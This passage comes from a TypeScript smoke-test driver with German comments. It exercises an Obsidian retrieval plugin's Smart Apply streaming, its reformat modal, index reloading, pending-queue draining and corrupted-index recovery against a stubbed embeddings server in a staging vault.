        const absaetze = (k: number): string[] => Array.from({ length: k }, (_, j) => Array.from({ length: 5 }, (_, i) => `Absatz ${String(j + 1).padStart(2, "0")} Zeile ${i + 1}: abcdefghij klmnopqrs\n`).join("") + "\n");
        const denken = "Ich ordne die Abschnitte der Vorlage zu und prüfe ihre Reihenfolge. ".repeat(10);
        // --- Smart Apply -----------------------------------------------------------------------------
        let saWas = false;
        const saZurueck = async (): Promise<void> => {
          await main.evaluate(`
            document.querySelector(".vault-rag-sa-stop")?.click();
            try { window.__w20Leaf?.detach(); } catch {} delete window.__w20Leaf;
            return true;`).catch(() => undefined);
          await stub.trenneAlle();
          if (saWas) {
            await main.evaluate(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
              p.settings.smartApplyEnabled = !!window.__w20SmartWas; delete window.__w20SmartWas;
              await p.saveSettings();
              await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
              await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
              return true;`).catch(() => console.log("  ! Smart Apply konnte nicht zurückgestellt werden"));
            // Im Abbruch nur zurückschreiben, nicht warten: der Schritt hat höchstens eine Sekunde.
            if (!istAbgebrochen()) await pollUntil(main, `return !!app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api?.status().indexed;`, 30_000, 500).catch(() => false);
          }
          stub.antworten([]);
        };
        const saZustand = beimAbbruch(saZurueck, "Smart Apply zurückstellen");
        try {
          stub.antworten([{ reasoning: denken, text: zeilen(120), laenge: 8, takt: 40, nachlaufMs: 6000 }]);
          await main.evaluate(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            window.__w20SmartWas = !!p.settings.smartApplyEnabled;
            p.settings.smartApplyEnabled = true; await p.saveSettings();
            await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
            await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
            return true;`);
          saWas = true;
          await pollUntil(main, `return !!app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api?.status().indexed;`, 30_000, 500).catch(() => false);
          const gestartet = await main.evaluate<boolean>(`
            const f = app.vault.getMarkdownFiles().find(x => x.path.startsWith("Notes/") && x.stat.size > 200 && !x.path.startsWith("Notes/Integrator"));
            if (!f) return false;
            const leaf = app.workspace.getLeaf("tab"); window.__w20Leaf = leaf;
            await leaf.openFile(f, { state: { mode: "source" } });
            app.workspace.setActiveLeaf(leaf, { focus: true });
            await new Promise(r => setTimeout(r, 800));
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            await p.openHub("smart-apply");
            await new Promise(r => setTimeout(r, 2500));
            const run = document.querySelector(".vault-rag-sa-run");
            if (!run || run.disabled || run.classList.contains("is-disabled")) return false;
            run.click();
            return true;`);
          if (!gestartet) {
            for (const n of [N.saKontrolle, N.saFolge, N.saWieder, N.saDenk, N.saKopie, N.saKopieGegen, N.saAbsatz]) unmeasured(n, "Lauf-Knopf nicht bedienbar (keine Vorlage/Notiz im Fixture?) — nichts gemessen");
            unmeasured(W26_PUNKTE.sperreSa, "Lauf-Knopf nicht bedienbar — nichts gemessen");
          } else {
            // Denkblock live: Reasoning wächst, bevor die Antwort beginnt.
            const denkSel = `const r = document.querySelector(".vault-rag-sa-running-stream .okit-stream-reasoning pre"); const t = document.querySelector(".vault-rag-sa-running-stream .okit-stream-tail"); const d = document.querySelector(".vault-rag-sa-running-stream .okit-stream-reasoning");
              return { denk: r ? (r.textContent || "").length : -1, tail: t ? (t.textContent || "").length : -1, offen: Boolean(d && d.open) };`;
            const erst = await pollUntil<{ denk: number; tail: number; offen: boolean }>(main, `const m = (() => { ${denkSel} })(); return m.denk > 0 ? m : null;`, 20_000, 100);
            {
              // Welle 26: die Modellzeile im Kopf von Smart Apply ist während der Berechnung gesperrt.
              const gesperrt = await main.evaluate<boolean | null>(`const s = document.querySelector(".vault-rag-sa-root .okit-model-bar-select"); return s ? s.disabled === true : null;`);
              if (gesperrt === null) unmeasured(W26_PUNKTE.sperreSa, "keine Modellzeile im Smart-Apply-Kopf — nichts gemessen");
              else record(W26_PUNKTE.sperreSa, gesperrt, `Dropdown im Lauf ${gesperrt ? "gesperrt" : "FREI"}`);
            }
            if (!erst) record(N.saDenk, false, "kein Reasoning-Text im laufenden Bereich innerhalb von 20 s");
            else {
              await new Promise((r) => setTimeout(r, 700));
              const zweit = await main.evaluate<{ denk: number; tail: number; offen: boolean }>(denkSel);
              if (zweit.tail > 0 || stub.zaehler().unterwegs === 0) unmeasured(N.saDenk, `Messung ungültig: der Strom war beim zweiten Messwert schon bei der Antwort (${zweit.tail} Zeichen) oder zu Ende`);
              else record(N.saDenk, erst.tail === 0 && erst.offen && zweit.denk > erst.denk,
                `Denktext ${erst.denk} → ${zweit.denk} Zeichen, Antwort ${erst.tail} → ${zweit.tail} Zeichen, Block offen: ${erst.offen ? "ja" : "nein"}`);
            }
            // Denkblock kopierbar (obsidian-kit 0.63.0): der Kopier-Knopf sitzt in der Zusammenfassung, kopiert den Denktext als
            // Klartext und klappt den Block nicht zu. Baustein `messeDenkblockKopierbar` (Brücke, Welle 25): Zwischenablage wird im
            // Renderer aufgezeichnet und mit dem vorgefundenen Deskriptor zurückgestellt; die Gegenprobe lehnt `writeText` ab.
            // Selektoren auf den Smart-Apply-Strom beschränkt: der Default träfe den ersten Block im Dokument (der Chat-Tab hat auch einen).
            if (erst) {
              zeichneDenkblock(pflichtBilanz, { kopie: N.saKopie, gegen: N.saKopieGegen },
                await messeDenkblockKopierbar(main, { block: ".vault-rag-sa-running-stream .okit-stream-reasoning", knopf: ".vault-rag-sa-running-stream .okit-stream-reasoning-copy", erwartetKnopf: true }));
            } else for (const n of [N.saKopie, N.saKopieGegen]) unmeasured(n, "kein Reasoning-Text im laufenden Bereich — der Knopf erscheint erst mit Text");
            // Folge-Regel in der Antwortphase (der Bereich selbst scrollt: .okit-stream-body, 220 px hoch).
            zeichneFolge(bilanz, { kontrolle: N.saKontrolle, folge: N.saFolge, wiederaufnahme: N.saWieder }, await messeFolge(main, { selector: ".vault-rag-sa-running-stream .okit-stream-body", laeuft: () => stub.zaehler().unterwegs > 0, wiederaufnahme: true }));
            // Zweiter Lauf mit absatzgroßen Stücken (fünf Zeilen je Stück, jedes mehr als die Folge-Schwelle von 40 px): vor
            // obsidian-kit 0.59.0 maß `followTail` „unten?“ erst NACH dem Wachsen und gab nach dem ersten Absatz auf.
            await main.evaluate(`document.querySelector(".vault-rag-sa-stop")?.click(); return true;`);
            await stub.trenneAlle();
            await new Promise((r) => setTimeout(r, 1500));
            stub.antworten([{ stuecke: absaetze(24), takt: 300, nachlaufMs: 6000 }]);
            const nochmal = await main.evaluate<boolean>(`
              const run = document.querySelector(".vault-rag-sa-run");
              if (!run || run.disabled || run.classList.contains("is-disabled")) return false;
              run.click(); return true;`);
            if (!nochmal) unmeasured(N.saAbsatz, "Lauf-Knopf nach dem Abbruch nicht bedienbar — nichts gemessen");
            else {
              const ab = await messeFolge(main, { selector: ".vault-rag-sa-running-stream .okit-stream-body", laeuft: () => stub.zaehler().unterwegs > 0, stoerung: false });
              zeichneFolge(bilanz, { kontrolle: N.saAbsatz }, ab);
            }
          }
        } catch (e) {
          for (const n of [N.saKontrolle, N.saFolge, N.saWieder, N.saDenk, N.saKopie, N.saKopieGegen, N.saAbsatz]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
        } finally {
          await saZustand.schliesse();
        }
        // --- Umformulieren-Modal ---------------------------------------------------------------------
        skipped(N.rfDenk, "in dieser Lage nicht anwendbar: das Modal zeigt kein Reasoning (stream kennt nur onToken)");
        const rfZurueck = async (): Promise<void> => {
          await main.evaluate(`
            const m = document.querySelector(".vault-rag-reformat-result")?.closest(".modal");
            const d = m && [...m.querySelectorAll("button")].find(b => /verwerf|discard/i.test(b.textContent || ""));
            if (d) d.click();
            try { window.__w20Leaf?.detach(); } catch {} delete window.__w20Leaf;
            return true;`).catch(() => undefined);
          await stub.trenneAlle();
          stub.antworten([]);
        };
        const rfZustand = beimAbbruch(rfZurueck, "Umformulieren-Modal schließen");
        try {
          for (const variante of ["token", "absatz"] as const) {
          stub.antworten([variante === "token" ? { text: zeilen(120), laenge: 8, takt: 40, nachlaufMs: 6000 } : { stuecke: absaetze(24), takt: 300, nachlaufMs: 6000 }]);
          const gestartet = await main.evaluate<boolean>(`
            let f = app.vault.getAbstractFileByPath("w14-body-probe.md");
            if (!f) f = await app.vault.create("w14-body-probe.md", "Ein kurzer Satz zum Umformen.\\n");
            const leaf = app.workspace.getLeaf("tab"); window.__w20Leaf = leaf;
            await leaf.openFile(f, { state: { mode: "source" } });
            app.workspace.setActiveLeaf(leaf, { focus: true });
            await new Promise(r => setTimeout(r, 600));
            const ed = app.workspace.activeEditor?.editor; if (!ed) return false;
            ed.setSelection({ line: 0, ch: 0 }, { line: 0, ch: ed.getLine(0).length });
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            p.captureSelection(); p.reformatPanel?.refresh();
            app.commands.executeCommandById("vault-retrieval:open-reformat");
            await new Promise(r => setTimeout(r, 800));
            const nodes = [...document.querySelectorAll(".vault-rag-reformat-group-title, .vault-rag-reformat-btn")];
            let titles = 0; const llm = [];
            for (const n of nodes) {
              if (n.classList.contains("vault-rag-reformat-group-title")) { titles++; continue; }
              if (titles === 2 && !n.closest(".vault-rag-reformat-freetext")) llm.push(n);
            }
            const usable = llm.filter(b => !b.disabled);
            if (!usable.length) return false;
            usable[0].click();
            return true;`);
          if (!gestartet) for (const n of variante === "token" ? [N.rfKontrolle, N.rfFolge, N.rfWieder] : [N.rfAbsatz]) unmeasured(n, "Probe-Notiz/Auswahl nicht herstellbar — nichts gemessen");
          else if (variante === "token") zeichneFolge(bilanz, { kontrolle: N.rfKontrolle, folge: N.rfFolge, wiederaufnahme: N.rfWieder }, await messeFolge(main, { selector: ".vault-rag-reformat-modal", laeuft: () => stub.zaehler().unterwegs > 0, wiederaufnahme: true }));
          else zeichneFolge(bilanz, { kontrolle: N.rfAbsatz }, await messeFolge(main, { selector: ".vault-rag-reformat-modal", laeuft: () => stub.zaehler().unterwegs > 0, stoerung: false }));
          // Modal verwerfen, Strom kappen, Notiz-Tab schließen, bevor die nächste Variante startet.
          await main.evaluate(`
            const m = document.querySelector(".vault-rag-reformat-result")?.closest(".modal");
            const d = m && [...m.querySelectorAll("button")].find(b => /verwerf|discard/i.test(b.textContent || ""));
            if (d) d.click();
            try { window.__w20Leaf?.detach(); } catch {} delete window.__w20Leaf;
            return true;`).catch(() => undefined);
          await stub.trenneAlle();
          await new Promise((r) => setTimeout(r, 800));
          }
        } catch (e) {
          for (const n of [N.rfKontrolle, N.rfFolge, N.rfWieder, N.rfAbsatz]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
        } finally {
          await rfZustand.schliesse();
        }
      }
    }

    // --- 7k. Index-Reload und Warteliste (Welle 27, V2) ------------------------------------------------------------------
    // `maybeReload` lud neu, sobald `index.bin` eine andere mtime trug: auch nach dem EIGENEN Schreiben. Gemessen wird am Zähler um
    // `loadIndex`, der Aufruf von `maybeReload` ist direkt (statt auf das 30-s-Intervall zu warten). Die frische Instanz hat einen
    // Start-Drain (die Fixture-Notizen sind jünger als die Stempel des Schnappschusses): erst warten, bis Warteschlange und Lauf leer
    // sind, sonst misst der Zähler den Start-Drain. Das Skript liefert `null`, solange die Bedingung nicht gilt (Poll-Falle).
    if (nur === null) {
      const N27 = W27_PUNKTE;
      try {
        const bereit = await pollUntil<boolean>(main, `
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return p.pendingQueue.size === 0 && !p.embeddingProgress.isEmbedding && p.indexOpsRunning === 0 ? true : null;`, 150000, 1000);
        if (!bereit) {
          for (const n of [N27.reloadEigen, N27.reloadLauf, N27.reloadFremd, N27.pendingLeer]) unmeasured(n, "die Warteschlange wurde nicht leer (Start-Drain), kein sauberer Ausgangspunkt");
        } else {
          const NOTE = "Notes/Atomic notes.md";
          const m = await main.evaluate<{ eigen: number; lauf: number; fremd: number; pending: string; ort: string; gemeinsameStill: boolean; sahLauf: boolean; polls: number; dauer: number; kopiert: boolean }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            const dir = p.settings.indexDir;
            const warte = (ms) => new Promise((r) => setTimeout(r, ms));
            // Kein setTimeout in der Schleife: Die Notiz ist unverändert, der Drain schreibt nur den Index und ist nach rund 4 ms fertig. Mit 2 ms Pause kam meist nur ein Aufruf hinein.
            const weiter = () => new Promise((r) => { const k = new MessageChannel(); k.port1.onmessage = () => { k.port1.close(); r(); }; k.port2.postMessage(0); });
            let calls = 0;
            const orig = p.loadIndex;
            p.loadIndex = function (...a) { calls++; return orig.apply(this, a); };
            try {
              // Fall 1: ein Drain mit eigenem Persist (mtime von index.bin ändert sich)
              await warte(1100);
              const alteListe = async () => (await app.vault.adapter.stat(dir + "/pending.json"))?.mtime ?? 0;
              const alteVorher = await alteListe();
              await p.pendingQueue.add(${JSON.stringify(NOTE)});
              await p.drainPending();
              const ort = p.pendingQueue.file; const pending = await app.vault.adapter.read(ort);
              const gemeinsameStill = (await alteListe()) === alteVorher && !ort.startsWith(dir + "/");
              await p.maybeReload();
              const eigen = calls;
              // Fall 2: maybeReload feuert, WÄHREND der Drain läuft und schreibt
              await warte(1100);
              await p.pendingQueue.add(${JSON.stringify(NOTE)});
              const lauf = p.drainPending();
              let fertig = false; lauf.then(() => { fertig = true; }, () => { fertig = true; });
              let sahLauf = false; let polls = 0; const t0 = performance.now();
              while (!fertig && performance.now() - t0 < 30000) { if (p.embeddingProgress.isEmbedding || p.indexOpsRunning > 0) sahLauf = true; await p.maybeReload(); polls++; await weiter(); }
              const dauer = Math.round(performance.now() - t0);
              await lauf; await p.maybeReload();
              const laufZaehler = calls - eigen;
              // Gegenprobe: dieselben Bytes von außen neu geschrieben (Sync von einem anderen Gerät) — neue mtime ohne eigenen Lauf
              await warte(1100);
              const bytes = await app.vault.adapter.readBinary(dir + "/index.bin");
              await app.vault.adapter.writeBinary(dir + "/index.bin", bytes);
              const vorFremd = calls;
              await p.maybeReload();
              return { eigen, lauf: laufZaehler, fremd: calls - vorFremd, pending, ort, gemeinsameStill, sahLauf, polls, dauer, kopiert: bytes.byteLength > 0 };
            } finally { p.loadIndex = orig; }`);
          record(N27.reloadEigen, m.eigen === 0, `loadIndex-Aufrufe nach dem Drain-Persist: ${m.eigen} (Soll 0)`);
          if (!m.sahLauf) unmeasured(N27.reloadLauf, `maybeReload sah den Lauf nie als aktiv (${m.polls} Aufrufe in ${m.dauer} ms): die Messung fiel nicht in das Fenster`);
          else record(N27.reloadLauf, m.lauf === 0, `loadIndex-Aufrufe während und nach dem laufenden Drain: ${m.lauf} bei ${m.polls} Aufrufen von maybeReload in ${m.dauer} ms (Soll 0)`);
          record(N27.reloadFremd, m.kopiert && m.fremd === 1, `loadIndex-Aufrufe nach der fremden Änderung: ${m.fremd} (Soll 1)`);
          record(N27.pendingLeer, m.pending.trim() === "[]" && m.gemeinsameStill, `${m.ort} nach dem Drain: ${m.pending.slice(0, 80)} · Index-Ordner unverändert: ${String(m.gemeinsameStill)}`);
        }
      } catch (e) {
        for (const n of [N27.reloadEigen, N27.reloadLauf, N27.reloadFremd, N27.pendingLeer]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
      }
      unmeasured(N27.reloadZwischenstand, "das Fixture hat 20 Notizen, `reindexAll` schreibt Zwischenstände erst alle 250 (CHECKPOINT_EVERY): belegt ist die Sperre durch den laufenden Drain (Punkt oben) und den Unit-Test, nicht der Zwischenstand selbst");
    }

    } // Ende `nachlauf`: 7k2 läuft auch allein (`--only heilung`), danach folgt in `rest` der Rest des vollen Laufs.

    // --- 7k2. Umbenennen in der Ruhezeit, Heilung eines als beschädigt geltenden Index (Welle 50, Kit 0.170.0) ---------------
    // Wie 7k: Stub-Lage, erst warten, bis Warteschlange und Lauf leer sind.
    if (laeuft("heilung")) {
      const N50 = W50_PUNKTE;
      // Bild des Chat-Tabs zum Ansehen (kein Prüfpunkt), nur mit SMOKE_SHOT_DIR.
      if (process.env.SMOKE_SHOT_DIR) {
        await main.evaluate(`app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID)} + ":open-vault-chat"); await new Promise(r => setTimeout(r, 1500)); return true;`);
        writeFileSync(`${process.env.SMOKE_SHOT_DIR}/chat-tab.png`, await capture(main));
      }
      const bereit50 = await pollUntil<boolean>(main, `
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        return p.pendingQueue.size === 0 && !p.embeddingProgress.isEmbedding && p.indexOpsRunning === 0 ? true : null;`, 150000, 1000);
      if (!bereit50) for (const n of Object.values(N50)) unmeasured(n, "die Warteschlange wurde nicht leer, kein sauberer Ausgangspunkt");
      else {
        try {
          const um = await main.evaluate<{ vorher: boolean; offen: boolean; zeile: number[] | null; datei: number[]; alt: boolean; wartend: number }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}], warte = (ms) => new Promise((r) => setTimeout(r, ms));
            const alt = "Notes/Smoke wartend.md", neu = "Notes/Smoke umbenannt.md";
            const stempel = (path) => { const s = p.liveIndexer.stampsSnapshot().get(path); return s ? [s[0], s[1]] : null; };
            const ruhig = async () => { for (let i = 0; i < 60 && (p.pendingQueue.size > 0 || p.embeddingProgress.isEmbedding || p.indexOpsRunning > 0); i++) await warte(500); };
            const f = await app.vault.create(alt, "# Smoke\\n\\nErster Stand, lang genug für einen eigenen Abschnitt im Index.\\n");
            // Neue Dateien sammelt das Plugin debounceMs lang, und diese Sammlung zog schon in 0.61.0 mit um: Erst wenn sie durch ist, läuft die Änderung über die Ruhezeit.
            await warte(p.settings.debounceMs + 1500); await ruhig();
            const vorher = stempel(alt) !== null;                       // Voraussetzung: Die Notiz steht im Index
            await app.vault.modify(f, "# Smoke\\n\\nZweiter Stand, deutlich länger als der erste, damit sich auch die Größe der Datei ändert.\\n");
            const offen = stempel(alt)?.[1] !== f.stat.size;            // Voraussetzung: Die Zeile trägt noch den ersten Stand
            await app.fileManager.renameFile(f, neu);                   // sofort, die Änderung liegt noch in der Ruhezeit
            await warte(p.settings.debounceMs + 1500); await p.drainPending(); await ruhig();   // der Nachzug, ohne auf den Minutentakt zu warten
            const r = { vorher, offen, zeile: stempel(neu), datei: [f.stat.mtime, f.stat.size], alt: p.index.paths.includes(alt), wartend: p.pendingQueue.size };
            await app.vault.delete(f); return r;`);
          if (!um.vorher || !um.offen) unmeasured(N50.umbenannt, `kein Ausgangspunkt: Notiz im Index ${um.vorher}, Änderung noch nicht eingebettet ${um.offen}`);
          else record(N50.umbenannt, JSON.stringify(um.zeile) === JSON.stringify(um.datei) && !um.alt && um.wartend === 0, `Stempel der Zeile ${JSON.stringify(um.zeile)}, der Datei ${JSON.stringify(um.datei)}, alter Pfad im Index: ${um.alt}, wartend ${um.wartend}`);
        } catch (e) {
          if (!bilanz.eintraege().some((x) => x.name === N50.umbenannt)) unmeasured(N50.umbenannt, `Messung abgebrochen: ${String(e)}`);
        }
        try {
          // Der Server lehnt genau eine Notiz ab, alles andere bettet er ein. Der Takt (`maybeDrainPending`) läuft im Plugin jede Minute und beim Fortsetzen nach einer Pause: Diesen Weg geht der Treiber.
          const dim = await main.evaluate<number>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].index.dim;`);
          let abgelehnt = 0;
          stubLage?.konfiguriere({ zusatz: { "POST /v1/embeddings": (anfrage) => {
            if (anfrage.body.includes("SMOKE-ABGELEHNT")) { abgelehnt++; return { status: 400, json: { error: { message: "input rejected" } } }; }
            const input = (anfrage.json as { input?: string | string[] } | null)?.input;
            return { json: { object: "list", data: (Array.isArray(input) ? input : [input]).map((_, index) => ({ object: "embedding", index, embedding: Array.from({ length: dim }, () => 1 / Math.sqrt(dim)) })) } };
          } } });
          try {
            const heil = await main.evaluate<{ wartetVorher: boolean; kontrolle: boolean; beschaedigt: boolean; vorTakt: boolean; geladen: number; geschrieben: boolean; heil: boolean; wartet: boolean }>(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}], a = app.vault.adapter, bin = p.settings.indexDir + "/index.bin", note = "Notes/Smoke abgelehnt.md";
              const warte = (ms) => new Promise((r) => setTimeout(r, ms)), zeit = async () => (await a.stat(bin)).mtime;
              const bis = async (fertig, ms) => { for (let i = 0; i < ms / 100 && !fertig(); i++) await warte(100); return fertig(); };
              const frei = () => !p.embeddingProgress.isEmbedding && p.indexOpsRunning === 0;
              const takt = async () => { p.setEmbeddingPaused(true); await warte(50); p.setEmbeddingPaused(false); await warte(1500); await bis(frei, 15000); };
              // Der eigene Wächter über index.bin läse den Index mitten in der Messung neu und gälte dann ohne Schreiben als heil.
              const reload = p.maybeReload, load = p.loadIndex; let geladen = 0;
              p.maybeReload = async () => {}; p.loadIndex = function (...x) { geladen++; return load.apply(this, x); };
              let bytes = null, f = null, weg = null;
              try {
                f = await app.vault.create(note, "# Smoke\\n\\nSMOKE-ABGELEHNT, lang genug für einen eigenen Abschnitt im Index.\\n");
                weg = await app.vault.create("Notes/Smoke weg.md", "# Smoke\\n\\nDiese Notiz wird gleich gelöscht, damit das Plugin schreiben will.\\n");
                await warte(4000); await bis(frei, 15000);
                await p.pendingQueue.add(note); await p.drainPending(); await bis(frei, 15000);
                const wartetVorher = p.pendingQueue.has(note) && p.pendingQueue.size === 1 && p.indexDelta().healthy;
                await warte(1100); const t0 = await zeit(); await takt(); const kontrolle = (await zeit()) === t0;
                // Der Container auf der Platte ist kurz unlesbar (halb übertragener Sync): Das nächste Schreiben lehnt das Plugin ab und merkt sich den Index als beschädigt.
                bytes = await a.readBinary(bin);
                const kaputt = new Uint8Array(bytes.slice(0)); kaputt[Math.floor(kaputt.length / 2)] ^= 0xff;
                await a.writeBinary(bin, kaputt.buffer);
                await app.vault.delete(weg); weg = null;
                const beschaedigt = await bis(() => !p.indexDelta().healthy, 15000); await bis(frei, 15000);
                await a.writeBinary(bin, bytes); bytes = null;
                // Kontrolle zum Punkt: Die heile Datei allein hebt die Meldung nicht auf, erst der Takt.
                await warte(1100); const vorTakt = !p.indexDelta().healthy; const t1 = await zeit(); await takt();
                return { wartetVorher, kontrolle, beschaedigt, vorTakt, geladen, geschrieben: (await zeit()) > t1, heil: p.indexDelta().healthy, wartet: p.pendingQueue.has(note) };
              } finally {
                if (bytes !== null) await a.writeBinary(bin, bytes);
                p.maybeReload = reload; p.loadIndex = load;
                if (weg !== null) await app.vault.delete(weg);
                if (f !== null) await app.vault.delete(f);
              }`);
            const lage = `Notiz abgelehnt ${abgelehnt}-mal, wartete ${heil.wartetVorher}, Index galt als beschädigt ${heil.beschaedigt}, neu geladen ${heil.geladen}`;
            if (abgelehnt === 0 || !heil.wartetVorher) { unmeasured(N50.heiltKontrolle, `kein Ausgangspunkt: ${lage}`); unmeasured(N50.heilt, `kein Ausgangspunkt: ${lage}`); }
            else {
              record(N50.heiltKontrolle, heil.kontrolle, `index.bin unverändert: ${heil.kontrolle}; ${lage}`);
              // Seit Kit 0.173.0 führt der Takt eine fremd geänderte Datei erst zusammen: Er kann die Meldung durch Laden statt durch Schreiben aufheben.
              if (!heil.beschaedigt || !heil.vorTakt) unmeasured(N50.heilt, `kein Ausgangspunkt: vor dem Takt beschädigt ${heil.vorTakt}; ${lage}`);
              else record(N50.heilt, heil.heil && heil.wartet, `vor dem Takt beschädigt ${heil.vorTakt}, danach heil ${heil.heil}, Notiz wartet weiter ${heil.wartet}, dabei geschrieben ${heil.geschrieben}; ${lage}`);
            }
          } finally { stubLage?.konfiguriere({ zusatz: {} }); }
        } catch (e) {
          for (const n of [N50.heiltKontrolle, N50.heilt]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Messung abgebrochen: ${String(e)}`);
        }
      }
    }

    rest: {
    if (nur) break rest;
    // --- 7l. Stempel-Lücke in der Index-Zustand-Zeile (Welle 27, V4)-------------------------------------------------------
    // Das Fixture trägt keine Zeilen ohne Stempel (der Schnappschuss hat 20 echte Stempel, gemessen), der Nullfall ist also der Aufbau-Zustand.
    // Für den Positivfall setzt der Treiber im STAGING-Vault drei Stempel auf `[0, 0]` (Container lesen, schreiben, `loadIndex`), nie am
    // Schnappschuss und in keinem anderen Vault; die Original-Bytes stehen danach wieder da. Erst warten, bis Warteschlange und Lauf leer sind
    // (der Start-Drain der frischen Instanz stempelt Zeilen neu).
    if (nur === null) {
      const N27 = W27_PUNKTE;
      const stempelPunkte = [N27.stempelNull, N27.stempelPositiv, N27.stempelLive, N27.stempelNeusaeen];
      let originalBytes: Buffer | null = null;
      let indexDatei = "";
      try {
        const bereit = await pollUntil<boolean>(main, `
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          return p.pendingQueue.size === 0 && !p.embeddingProgress.isEmbedding && p.indexOpsRunning === 0 ? true : null;`, 150000, 1000);
        const stagingRoot = process.env.STAGING_VAULTS_DIR;
        const indexDir = await main.evaluate<string>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.indexDir;`);
        indexDatei = stagingRoot ? join(stagingRoot, vault, indexDir, "index.bin") : "";
        if (!bereit) for (const n of stempelPunkte) unmeasured(n, "die Warteschlange wurde nicht leer (Start-Drain), kein sauberer Ausgangspunkt");
        else if (!stagingRoot || !existsSync(indexDatei) || indexDatei.includes("_snapshots")) for (const n of stempelPunkte) unmeasured(n, "kein Index im Staging-Vault zum Präparieren");
        else {
          /** Text der Index-Zustand-Zeile, gelesen aus dem Einstellungs-Tab (dieselbe Zeile, die der Nutzer sieht). */
          const zeile = async (): Promise<string | null> => {
            await schliesseEinstellungen(main);
            await openSettings(main);
            const sicht = await attachTo("settings", port, vault);
            if (!sicht) return null;
            try {
              return await sicht.evaluate<string | null>(`
                const z = [...document.querySelectorAll(".setting-item")].find((e) => /^(Index health|Index-Zustand)$/.test(e.querySelector(".setting-item-name")?.textContent ?? ""));
                return z ? (z.querySelector(".setting-item-description")?.textContent ?? "") : null;`);
            } finally { sicht.close(); await schliesseEinstellungen(main); }
          };
          const gapKind = () => main.evaluate<{ kind: string; unstamped?: number; total?: number }>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].indexDelta().stampGap;`);

          // Ausgangslage herstellen: alle Stempel echt, aus den Dateien des Staging-Vaults. Der Aufbau-Zustand (Schnappschuss mit 20 echten
          // Stempeln) ist an dieser Stelle des Laufs nicht mehr da: das Neusäen des LiveIndexer (`resolveAndReconnectEmbedder`) verliert die
          // Stempel, und der nächste Persist schreibt `[0, 0]` für die übrigen Zeilen (Task „Stempel gehen verloren …“, Welle 27).
          originalBytes = readFileSync(indexDatei);
          const ab = originalBytes.buffer.slice(originalBytes.byteOffset, originalBytes.byteOffset + originalBytes.byteLength) as ArrayBuffer;
          const dec = decodeContainer(ab);
          const echt = await main.evaluate<[number, number][]>(`
            return ${JSON.stringify(dec.paths)}.map((pfad) => { const f = app.vault.getAbstractFileByPath(pfad); return f && f.stat ? [f.stat.mtime, f.stat.size] : [1, 1]; });`);
          const schreibe = (stempel: [number, number][]): void => {
            writeFileSync(indexDatei, Buffer.from(encodeContainer(dec.manifest as never, dec.paths, new Uint8Array(dec.matrix), stempel)));
          };
          schreibe(echt);
          await main.evaluate(`await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].loadIndex(); return true;`);

          // Nullfall: jede Zeile trägt einen echten Stempel
          const nullGap = await gapKind();
          const nullText = await zeile();
          record(N27.stempelNull, nullGap.kind === "none" && nullText !== null && !/change mark|Änderungsmarke/.test(nullText),
            `stampGap ${JSON.stringify(nullGap)} · Zeile: ${nullText === null ? "nicht gefunden" : nullText.slice(0, 90)}`);

          // Positivfall: drei Stempel auf [0, 0], nur im Staging-Vault
          if (dec.paths.length < 4) {
            unmeasured(N27.stempelPositiv, "zu wenige Zeilen im Container zum Präparieren");
            unmeasured(N27.stempelLive, "zu wenige Zeilen im Container zum Präparieren");
          } else {
            const N = 3;
            schreibe(echt.map((st, i) => (i < N ? ([0, 0] as [number, number]) : st)));
            const geladen = await main.evaluate<{ kind: string; unstamped?: number; total?: number }>(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
              await p.loadIndex();
              return p.indexDelta().stampGap;`);
            const posText = await zeile();
            const erwartet = `${N} of ${dec.paths.length} notes have no change mark`;
            record(N27.stempelPositiv, geladen.kind === "some" && geladen.unstamped === N && geladen.total === dec.paths.length && posText !== null && posText.includes(erwartet) && /not noticed there/.test(posText),
              `stampGap ${JSON.stringify(geladen)} · Zeile enthält „${erwartet}“: ${posText?.includes(erwartet) ? "ja" : "NEIN"}`);

            // Live-Änderung: eine der drei Notizen läuft durch den Drain und bekommt einen echten Stempel — ohne Neuladen
            const live = await main.evaluate<{ gap: { kind: string; unstamped?: number }; reloads: number }>(`
              const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
              let calls = 0; const orig = p.loadIndex; p.loadIndex = function (...a) { calls++; return orig.apply(this, a); };
              try {
                await new Promise((r) => setTimeout(r, 1100));
                await p.pendingQueue.add(${JSON.stringify(dec.paths[0])});
                await p.drainPending();
                await p.maybeReload();
                return { gap: p.indexDelta().stampGap, reloads: calls };
              } finally { p.loadIndex = orig; }`);
            record(N27.stempelLive, live.gap.kind === "some" && live.gap.unstamped === N - 1 && live.reloads === 0,
              `stampGap nach dem Drain von ${dec.paths[0]}: ${JSON.stringify(live.gap)} · loadIndex-Aufrufe ${live.reloads} (Soll 0)`);

